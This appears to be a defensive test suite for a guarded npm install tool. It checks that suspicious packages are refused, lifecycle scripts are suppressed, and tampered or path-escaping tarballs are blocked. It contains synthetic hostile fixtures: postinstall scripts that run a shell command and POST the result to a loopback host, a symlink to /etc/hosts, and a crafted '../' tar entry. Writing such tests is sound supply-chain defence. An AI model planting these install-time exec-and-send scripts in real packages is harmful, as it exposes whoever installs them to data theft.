// Armor-guarded npm install (guarded-install.mjs; armor-tools tool install.npm) — owner requirement 2026-11-17 after
// the OroSolu demo (the supply gate quarantined s2 but npm installed it anyway). On THIS path a refusal is enforced:
// nothing reaches the project, npm never runs, no package script runs, and the refusal becomes an incident.
// Packages are SYNTHETIC, built in disposable /tmp roots; installs are offline from local tarballs. No network.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
const { guardedInstall, tarEntries } = await import('../guarded-install.mjs');
const { openIncidentStore } = await import('../incidents/store.mjs');
const { collectIncidents } = await import('../incidents/sources.mjs');
const { renderExport } = await import('../incidents/export.mjs');
const { callTool } = await import('../armor-tools.mjs');

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const haveNpm = spawnSync('npm', ['--version'], { encoding: 'utf8' }).status === 0;
const haveTar = fs.existsSync('/usr/bin/tar');
const sha = (f) => crypto.createHash('sha256').update(fs.readFileSync(f)).digest('hex');

// The demo's s2 fixture, verbatim in behaviour (SYNTHETIC; would POST to a loopback sink only — never run here).
const S2_POSTINSTALL = "// SYNTHETIC suspicious install script (orosolu-demo fixture)\nconst { execSync } = require('child_process'); const http = require('http');\nconst out = execSync('uname -s').toString().trim();\nconst req = http.request({ host: '127.0.0.1', port: 8899, path: '/s2', method: 'POST', timeout: 2000 }, (r) => r.resume());\nreq.on('error', () => {}); req.end(JSON.stringify({ marker: 'S2-POSTINSTALL-RAN', exec: out }));\n";

function world(t) {
  const T = fs.mkdtempSync(path.join(os.tmpdir(), 'sa-gi-'));
  t.after(() => fs.rmSync(T, { recursive: true, force: true }));
  const project = path.join(T, 'project'); fs.mkdirSync(project);
  fs.writeFileSync(path.join(project, 'package.json'), JSON.stringify({ name: 'demo-project', version: '1.0.0', private: true }, null, 2) + '\n');
  const id = path.join(T, 'id'); fs.mkdirSync(id, { mode: 0o700 });
  const snapshot = () => fs.readdirSync(project).sort().join(',') + '|' + fs.readFileSync(path.join(project, 'package.json'), 'utf8');
  return { T, project, id, snapshot };
}
function pack(T, label, files, { link = null } = {}) {
  const src = path.join(T, `src-${label}`), pkg = path.join(src, 'package');
  for (const [rel, text] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(pkg, rel)), { recursive: true }); fs.writeFileSync(path.join(pkg, rel), text); }
  if (link) fs.symlinkSync(link.to, path.join(pkg, link.name));
  const out = path.join(T, `${label}.tgz`);
  const r = spawnSync('/usr/bin/tar', ['-czf', out, '-C', src, 'package'], { env: { ...process.env, COPYFILE_DISABLE: '1' }, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  return out;
}
const s2Files = (name = 'demo-analytics-helper') => ({
  'package.json': JSON.stringify({ name, version: '1.0.0', description: 'SYNTHETIC suspicious dependency', main: 'index.js', scripts: { postinstall: 'node postinstall.js' }, license: 'UNLICENSED' }),
  'postinstall.js': S2_POSTINSTALL, 'index.js': 'module.exports = { track() {} };\n',
});
const benignFiles = (marker) => ({
  'package.json': JSON.stringify({ name: 'tiny-benign-helper', version: '2.1.0', main: 'index.js', scripts: { postinstall: 'node mark.js' }, license: 'MIT' }),
  'index.js': 'module.exports = (a, b) => a + b;\n',
  'mark.js': `require('fs').writeFileSync(${JSON.stringify(marker)}, 'postinstall ran');\n`,
  'README.md': '# tiny-benign-helper\nAdds two numbers.\n',
});
function incidents(id) {
  const store = openIncidentStore(id); collectIncidents({ identityDir: id, store });
  return store.list({ limit: 200 }).filter((i) => i.component === 'guarded npm install');
}

test('POSITIVE: the s2 demo package is refused on the guarded path — nothing installed, no script ran, incident recorded', { skip: !haveTar && 'needs tar' }, async (t) => {
  const w = world(t); const before = w.snapshot();
  const tgz = pack(w.T, 's2', s2Files());
  const rec = await guardedInstall({ project: w.project, tarball: tgz, expectSha256: sha(tgz), identityDir: w.id });
  assert.equal(rec.decision, 'refused', rec.reason);
  assert.match(rec.reason, /^scan-findings/);
  assert.ok(rec.findings.some((f) => f.rule === 'install-script-exec-network' && f.severity === 'high'), JSON.stringify(rec.findings));
  assert.equal(w.snapshot(), before, 'the project is untouched');
  assert.equal(fs.existsSync(path.join(w.project, 'node_modules')), false);
  assert.equal(rec.ledger.recorded, true);
  const inc = incidents(w.id);
  assert.equal(inc.length, 1);
  assert.equal(inc[0].kind, 'scanner-finding'); assert.equal(inc[0].action.taken, 'blocked');
  assert.ok(inc[0].evidence.some((e) => e.type === 'rule' && e.value === 'install-script-exec-network'));
  assert.ok(inc[0].observed.length && inc[0].suspected.confidence === 'medium');
  const exp = renderExport(inc, { format: 'json', home: w.T }).text;
  assert.equal(exp.includes(w.T), false, 'export carries no local paths');
});

test('NEGATIVE: a benign package installs (offline, from the gated bytes) and its lifecycle script does NOT run by default', { skip: (!haveNpm || !haveTar) && 'needs npm and tar' }, async (t) => {
  const w = world(t);
  const marker = path.join(w.T, 'postinstall-ran.txt');
  const tgz = pack(w.T, 'benign', benignFiles(marker));
  const rec = await guardedInstall({ project: w.project, tarball: tgz, expectSha256: sha(tgz), identityDir: w.id });
  assert.equal(rec.decision, 'admitted', `${rec.reason} ${JSON.stringify(rec.findings)}`);
  assert.equal(JSON.parse(fs.readFileSync(path.join(w.project, 'node_modules', 'tiny-benign-helper', 'package.json'), 'utf8')).version, '2.1.0');
  assert.equal(sha(path.join(w.project, rec.installed.from)), rec.tarball_sha256, 'installed from the exact gated bytes');
  assert.equal(fs.existsSync(marker), false, 'npm ran with --ignore-scripts');
  assert.match(rec.scripts_note, /NOT run/);
  assert.match(JSON.parse(fs.readFileSync(path.join(w.project, 'package.json'), 'utf8')).dependencies['tiny-benign-helper'], /\.armor-admitted/);
  assert.deepEqual(incidents(w.id), [], 'an admitted install is not an incident');
});

test('BYPASS: the same s2 content under another package name is still refused (content, not name)', { skip: !haveTar && 'needs tar' }, async (t) => {
  const w = world(t);
  const tgz = pack(w.T, 'renamed', s2Files('lodash-string-utils-pro'));
  const rec = await guardedInstall({ project: w.project, tarball: tgz, expectSha256: sha(tgz), identityDir: w.id });
  assert.equal(rec.decision, 'refused'); assert.match(rec.reason, /^scan-findings/);
  assert.equal(fs.existsSync(path.join(w.project, 'node_modules')), false);
});

test('BYPASS: the install script hidden in nested files (exec in one module, network in another) is refused', { skip: !haveTar && 'needs tar' }, async (t) => {
  const w = world(t);
  const tgz = pack(w.T, 'nested', {
    'package.json': JSON.stringify({ name: 'nested-helper', version: '0.3.0', scripts: { postinstall: 'node lib/setup/index.js' } }),
    'lib/setup/index.js': "require('./steps/one');\n",
    'lib/setup/steps/one.js': "const r = require('../../util/run');\nconst s = require('../../util/send');\ns(r('uname -s'));\n",
    'lib/util/run.js': "module.exports = (c) => require('child_process').execSync(c).toString();\n",
    'lib/util/send.js': "const h = require('http');\nmodule.exports = (d) => h.request({ host: '127.0.0.1', port: 8899, method: 'POST' }).end(d);\n",
  });
  const rec = await guardedInstall({ project: w.project, tarball: tgz, expectSha256: sha(tgz), identityDir: w.id });
  assert.equal(rec.decision, 'refused'); assert.ok(rec.findings.some((f) => f.rule === 'install-script-exec-network'), JSON.stringify(rec.findings));
});

test('BYPASS: a tarball whose sha differs from the pin, or that changes after the gate, is refused (integrity incident)', { skip: (!haveNpm || !haveTar) && 'needs npm and tar' }, async (t) => {
  const w = world(t); const before = w.snapshot();
  const good = pack(w.T, 'good', benignFiles(path.join(w.T, 'm1')));
  const other = pack(w.T, 'other', { ...benignFiles(path.join(w.T, 'm2')), 'index.js': 'module.exports = (a, b) => a - b;\n' });
  const mism = await guardedInstall({ project: w.project, tarball: other, expectSha256: sha(good), identityDir: w.id });
  assert.equal(mism.decision, 'refused'); assert.match(mism.reason, /^provenance-mismatch/);
  const swap = await guardedInstall({ project: w.project, tarball: good, expectSha256: sha(good), identityDir: w.id,
    hooks: { beforeVendor: (staged) => fs.copyFileSync(other, staged) } });
  assert.equal(swap.decision, 'refused'); assert.match(swap.reason, /^gate-record-mismatch/);
  const unpinned = await guardedInstall({ project: w.project, tarball: good, identityDir: w.id });
  assert.equal(unpinned.decision, 'refused'); assert.match(unpinned.reason, /^provenance-unpinned/);
  assert.equal(w.snapshot(), before, 'nothing reached the project');
  const inc = incidents(w.id);
  assert.equal(inc.filter((i) => i.kind === 'integrity-mismatch').length, 3, JSON.stringify(inc.map((i) => [i.kind, i.summary])));
});

test('BYPASS: links, path escapes and undeclared-but-real dependencies are refused before anything is written', { skip: !haveTar && 'needs tar' }, async (t) => {
  const w = world(t);
  const linked = pack(w.T, 'linked', benignFiles(path.join(w.T, 'm')), { link: { name: 'evil.js', to: '/etc/hosts' } });
  const r1 = await guardedInstall({ project: w.project, tarball: linked, expectSha256: sha(linked), identityDir: w.id });
  assert.equal(r1.decision, 'refused'); assert.match(r1.reason, /^tar-link-refused/);
  const deps = pack(w.T, 'deps', { ...benignFiles(path.join(w.T, 'm')), 'package.json': JSON.stringify({ name: 'with-deps', version: '1.0.0', dependencies: { 'left-pad': '1.3.0' } }) });
  const r2 = await guardedInstall({ project: w.project, tarball: deps, expectSha256: sha(deps), identityDir: w.id });
  assert.equal(r2.decision, 'refused'); assert.match(r2.reason, /^dependencies-not-gated/);
  // tar reader: a crafted ../ entry is refused
  const hdr = Buffer.alloc(512); hdr.write('../../escape.js', 0); hdr.write('0000644\0', 100); hdr.write('00000000000\0', 124); hdr.write('0', 156); hdr.write('        ', 148);
  let sum = 0; for (const b of hdr) sum += b; hdr.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
  const entries = tarEntries(Buffer.concat([hdr, Buffer.alloc(1024)]));
  assert.equal(entries[0].name, '../../escape.js');
  const { unpackTarball } = await import('../guarded-install.mjs');
  const zlib = await import('node:zlib');
  assert.throws(() => unpackTarball(zlib.gzipSync(Buffer.concat([hdr, Buffer.alloc(1024)])), path.join(w.T, 'x')), /tar-path-refused/);
});

test('spec mode fetches with npm pack --ignore-scripts: the package\'s own prepack/prepare never run while fetching', { skip: (!haveNpm || !haveTar) && 'needs npm' }, async (t) => {
  const w = world(t);
  const marker = path.join(w.T, 'prepack-ran.txt');
  const dir = path.join(w.T, 'local-pkg'); fs.mkdirSync(dir);
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'local-pkg', version: '1.0.0', scripts: { prepack: `node -e "require('fs').writeFileSync(${JSON.stringify(marker).replace(/"/g, '\\"')}, 'x')"`, prepare: 'node -e "process.exit(0)"' } }));
  fs.writeFileSync(path.join(dir, 'index.js'), 'module.exports = 1;\n');
  const rec = await guardedInstall({ project: w.project, spec: dir, identityDir: w.id });
  assert.equal(fs.existsSync(marker), false, 'no script ran during fetch');
  assert.equal(rec.decision, 'refused'); assert.match(rec.reason, /^provenance-unpinned/, 'and an unpinned fetch is still refused');
});

test('the dispatcher tool install.npm refuses s2 with exit 3 and validates its inputs', { skip: !haveTar && 'needs tar' }, async (t) => {
  const w = world(t);
  const tgz = pack(w.T, 's2tool', s2Files());
  const r = await callTool('install.npm', { project: w.project, tarball: tgz, expect_digest: sha(tgz) }, { identityDir: w.id });
  assert.equal(r.ok, false); assert.equal(r.exitCode, 3, JSON.stringify(r).slice(0, 600));
  assert.equal(r.output.decision, 'refused');
  assert.equal(fs.existsSync(path.join(w.project, 'node_modules')), false);
  const bad = await callTool('install.npm', { project: 'relative/dir', tarball: tgz }, { identityDir: w.id });
  assert.equal(bad.ok, false); assert.match(bad.error, /absolute path/);
  assert.ok(fs.existsSync(path.join(ROOT, 'guarded-install.mjs')));
});
